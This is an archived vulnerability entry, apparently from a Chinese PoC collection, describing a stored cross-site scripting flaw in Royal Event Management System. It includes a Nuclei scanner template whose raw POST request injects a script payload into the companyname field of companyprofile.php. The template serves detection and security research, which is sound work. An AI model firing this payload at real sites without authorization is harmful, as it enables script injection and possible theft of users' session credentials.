---
title: 'royalevent-stored-xss: Royal Event Management System - Stored Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Royal Event Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/royalevent/royalevent-stored-xss.yaml
biupoc_url: https://poc.biu.life/ti/IZgbuHYv9ZosH9TbHO7B_AeWYJgy9FKHOI-CChrpXsVAr9AaSm6ct1n2Md6BVRs4srespQOMhZQ8ICVxXTqyM-J2A19fBVJy8V0-RaicmO5MzC9ek0vc69-Dl5FCmzPd
references:
- https://app.opencve.io/cve/?vendor=event_management_system_project
- https://s4e.io/tools/royal-event-management-system-stored-cross-site-scripting
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://www.exploit-db.com/exploits/50934
---

# royalevent-stored-xss: Royal Event Management System - Stored Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IZgbuHYv9ZosH9TbHO7B_AeWYJgy9FKHOI-CChrpXsVAr9AaSm6ct1n2Md6BVRs4srespQOMhZQ8ICVxXTqyM-J2A19fBVJy8V0-RaicmO5MzC9ek0vc69-Dl5FCmzPd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Royal Event Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Royal Event Management System contains a stored cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: royalevent-stored-xss

info:
  name: Royal Event Management System - Stored Cross-Site Scripting
  author: ritikchaddha
  severity: high
  description: |
    Royal Event Management System contains a stored cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://packetstormsecurity.com/files/166479/Royale-Event-Management-System-1.0-Cross-Site-Scripting.html
    - https://www.sourcecodester.com/sites/default/files/download/oretnom23/Royal%20Event.zip
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
  tags: xss,unauthenticated,cms,royalevent,packetstorm,vuln

http:
  - raw:
      - |
        POST /royal_event/companyprofile.php HTTP/1.1
        Host: {{Hostname}}

        companyname=%3E%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E&regno=test&companyaddress=&companyemail=&country=India&mobilenumber=1234567899&submit=

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'value="><script>alert(document.domain)</script>" >'

      - type: status
        status:
          - 302
# digest: 4a0a00473045022033f4c479f966d68527c36612b08e8d47b6e4287f13bf6f40adb31599ae49ae86022100e3b3f20d75261255ffde2872cb9dd3398595e13ee4b105adb72e59cb171a600f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_royalevent-stored-xss-royal-event-management-system-stored-cross-site-scripting.yaml`](../../pocs/2025/2025_royalevent-stored-xss-royal-event-management-system-stored-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/royalevent/royalevent-stored-xss.yaml
- https://app.opencve.io/cve/?vendor=event_management_system_project
- https://s4e.io/tools/royal-event-management-system-stored-cross-site-scripting
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://www.exploit-db.com/exploits/50934
